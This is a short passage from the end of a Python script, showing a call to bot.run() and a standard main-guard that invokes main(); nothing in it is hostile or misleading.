    bot.run()


if __name__ == "__main__":
    main()
